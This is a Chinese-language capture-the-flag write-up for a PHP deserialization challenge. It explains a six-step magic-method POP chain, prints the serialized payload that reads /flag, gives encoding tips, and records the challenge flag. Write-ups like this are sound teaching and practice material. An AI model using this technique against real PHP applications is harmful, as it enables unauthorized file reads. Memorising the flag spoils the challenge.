# [NewStarCTF] UnserializeOne · 六段 pop 链

- 日期：2026-11-12（连刷 20 题 · 第 14 题）
- 方向：Web / PHP 反序列化（BUUCTF）
- 结果：`accepted=true`，1 分，attempt=1
- flag：`CTF2{50978c37-b58b-4a60-ba9c-8888426e7b5b}`

## 信号

四个类，链路清晰：

```
Start::__destruct  -> echo $this->name           (name 是对象则触发 __toString)
Sec::__toString    -> $this->obj->check($this->var)  (obj 无 check -> __call)
Easy::__call       -> $this->cla = clone $var[0]      (clone 对象 -> __clone)
eeee::__clone      -> isset($this->obj->cmd)          (obj 是 Start -> __isset)
Start::__isset     -> ($this->func)()                 (func 是 Sec 对象 -> __invoke)
Sec::__invoke      -> echo file_get_contents('/flag')
```

## 假设与排序

- **H1**：按上面的链构造对象图 → 唯一出口。
- H2：直接 `unserialize` 一个 Sec → 没有 `__destruct`，不触发，排除。

## 验证

第一版把 `Sec->var` 写成了 `a:1:{i:0;<eeee>}`（数组），页面无任何输出。原因：`__call($fun,$var)` 的 `$var` 是**调用参数打包成的数组**，源码只传了一个参数，所以 `$var[0] === $this->var`。改成直接放 `eeee` 对象后成功。

```
O:5:"Start":1:{s:4:"name";O:3:"Sec":2:{s:8:"\0Sec\0obj";O:4:"Easy":0:{}
s:8:"\0Sec\0var";O:4:"eeee":1:{s:3:"obj";O:5:"Start":1:{s:7:"\0*\0func";O:3:"Sec":0:{}}}}}}
```

## 突破口

`__call` 的参数数组是**多套一层**的：把它当普通数组取 `[0]` 才是真正的第一个实参。链条里每一跳的"参数形状"都要按函数签名重算，不能凭直觉。

## 陷阱

- `private` 属性名必须写 `\0Sec\0obj`（长度 8），`protected` 写 `\0*\0func`（长度 7）；算错一个字节，`unserialize` 静默失败，页面只显示源码、不报任何错。
- 表单里传 `null` 字节要 URL 编码成 `%00`；用 `requests` 的 dict 有时会被二次处理，显式 `quote` 更稳。
- 验证链是否通，看响应末尾有没有追加 `Welcome to NewStarCTF, ...`——源码里也有这句，必须看**尾部**而不是全文 `in`。
